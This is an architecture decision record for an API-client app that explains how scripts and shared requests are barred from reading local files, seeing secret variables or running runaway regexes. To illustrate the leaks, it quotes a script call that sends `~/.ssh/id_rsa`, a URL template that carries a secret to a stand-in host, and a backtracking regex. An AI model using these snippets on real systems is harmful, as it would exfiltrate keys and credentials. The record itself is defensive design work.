# ADR 0084: Scripts get no files and no secrets; requests upload only files chosen on this computer

Status: accepted (2026-12-09; security #229). Amends ADR 0035, point 3.

## Context
ADR 0035 point 3 treated scripts as trusted because "a script can do no more than a request". That stopped being
true. Collections now arrive from teammates through sync and from Postman or cURL imports, and scripts gained
`pm.sendRequest`, which ADR 0035 itself named as the moment to revisit. A script in a pulled collection runs the next
time the user presses Send in it, with nothing on screen. The security scan of 2026-12-09 found three ways to leak:

1. `pm.sendRequest({ body: { mode: 'file', file: { src: '~/.ssh/id_rsa' } } })` read any local file and sent it.
2. Stored requests from an import or a pull can hold a binary-body or form-data file path (`PostmanImporter`,
   `CurlImporter` `-T` / `-F @file`) that is read on Send, so a shared request can upload any local file.
3. `VariableSnapshot.Of` copied every variable, `Secret` ones included, into the script, which could then send them
   to any host with `pm.sendRequest`.

Jint's `TimeoutInterval` also does not interrupt .NET's regex engine: `/(a+)+$/.test('a'.repeat(40) + 'b')` ran for
about 16 s (measured), past the 5 s script limit.

## Options considered
- **Trust prompt for pulled and imported scripts** (Postman has none; Insomnia asks per plugin). A persisted, synced
  trust flag is easy for the sender to forge, so it would have to be a local list of approved script hashes, a
  prompt in the send path and a review UI. More code and a dialog on every teammate edit. Deferred (see below).
- **A working folder (Postman's model)**: uploads only from one folder. Breaks every request that points at a file
  elsewhere, and `~/` is the obvious folder to pick, which still holds `~/.ssh`.
- **Strip file paths on import and pull**: a pull of one's own request from another device would lose its path, and
  the pull path is easy to miss in future sync code.
- **Chosen: close each leak where it happens, with no new UI.**

## Decision
1. **Scripts have no file access.** `gm.sendRequest` with `body.mode = 'file'` (or a `file` key) or a form-data part
   of `type: 'file'` throws `gm.sendRequest cannot send a file: scripts have no access to local files.` and sends
   nothing (`ScriptContextBridge.ParseSendRequest`).
2. **Scripts do not see secret variables.** `VariableSnapshot.Of` leaves out `Secret = true` variables in every scope,
   so `gm.environment.get`, `gm.variables.replaceIn` and the `{{…}}` in a `gm.sendRequest` do not resolve them. The
   request itself still resolves them when it is sent (`ScriptScopes.Merge`), and a script may still *set* a secret
   variable (it keeps its Secret flag, ADR 0035 point 7). A script that needs a value must use a plain variable.
3. **A request uploads only files the user chose on this computer.** `RequestSettings.ChosenFiles` holds the full
   paths picked through the app's file pickers (binary body, form-data grid). `RequestExecutor` checks every file the
   request would read (after variables and `..` are resolved) before it builds the message; any other path fails
   with "Not sent: the file '…' was not chosen on this computer. Choose it again with the file button to upload it."
   Nothing is read. Settings are saved locally and never synced, so a path from a pull, an import, a cURL paste or a
   script is never on the list. Paths compare case-insensitively on Windows and macOS. Schema 20 → 21 adds the list
   (empty step, corpus `43-chosen-files.json`); existing file requests must be chosen once more after the upgrade.
   This is deliberate: a pre-filled list would also approve any malicious path already imported.
4. **Regex limit.** The engine is created with `RegexTimeoutInterval(1 s)`; a timed-out match ends the script with
   "Script stopped: a regular expression ran longer than 1 s."

## Trade-offs and what is left
- Postman scripts that read a secret (to sign a request or fetch a token with a client secret) stop working until
  the variable is made plain. Accepted: those are exactly the values a hostile script wants.
- A pre-request script can still rewrite `gm.request` (for example its URL) to a template such as
  `https://other.example/?k={{secret}}`, which resolves when the request is sent. This is the same power a shared
  request already has in its own URL (ADR 0035 point 3), but hidden. Closing it needs the trust prompt above; it is
  tracked as a follow-up rather than done here.
- Typing a file path by hand no longer uploads it; the file button must be used once per file.

## How it is verified
- `SendRequestTests`: file bodies fail with the error above and nothing is sent; a form-data text field still sends.
- `ScriptedRequestTests`: a secret is invisible to `get`, `replaceIn` and `gm.sendRequest`, yet the request uses it.
- `ChosenFilesTests`: unchosen binary and form-data files, Postman- and cURL-imported paths are not read; chosen ones
  upload; variables and `..` are resolved before the check; an empty file field keeps its own error.
- `ChosenFilesViewModelTests`: the binary and form-data pickers record what was picked; a cancelled pick records nothing.
- `ScriptSandboxTests`: catastrophic backtracking stops before the 5 s limit with the regex message.
